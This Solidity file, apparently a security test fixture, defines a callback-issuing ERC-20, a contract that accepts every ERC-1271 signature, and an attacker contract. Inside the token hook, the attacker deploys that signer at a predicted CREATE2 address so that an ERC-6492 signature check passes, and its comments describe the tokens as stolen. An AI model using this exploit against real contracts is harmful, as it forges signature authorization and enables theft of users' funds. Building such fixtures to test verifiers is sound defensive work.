// SPDX-License-Identifier: CC0-1.0
pragma solidity ^0.8.24;

import { ERC20 } from "@openzeppelin/contracts/token/ERC20/ERC20.sol";

interface ITokenRecipient {
    function onTokenReceived(address from, uint256 amount) external;
}

/// @dev ERC-20 that calls back a contract recipient after every transfer, as ERC-777 and
/// similar hook tokens do.
contract HookToken is ERC20("Hook", "HOOK") {
    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }

    function _update(address from, address to, uint256 value) internal override {
        super._update(from, to, value);
        if (from != address(0) && to.code.length > 0) ITokenRecipient(to).onTokenReceived(from, value);
    }
}

contract AlwaysValid1271 {
    function isValidSignature(bytes32, bytes calldata) external pure returns (bytes4) {
        return 0x1626ba7e;
    }
}

/// @dev Receives stolen tokens and, inside the token hook, deploys an always-valid ERC-1271
/// signer at the counterfactual owner address so the 6492 check that follows passes.
contract HookAttacker is ITokenRecipient {
    bytes32 internal constant SALT = keccak256("6492 owner");

    function signerAddress() external view returns (address) {
        return address(
            uint160(
                uint256(
                    keccak256(
                        abi.encodePacked(
                            bytes1(0xff), address(this), SALT, keccak256(type(AlwaysValid1271).creationCode)
                        )
                    )
                )
            )
        );
    }

    function onTokenReceived(address, uint256) external {
        new AlwaysValid1271{ salt: SALT }();
    }
}
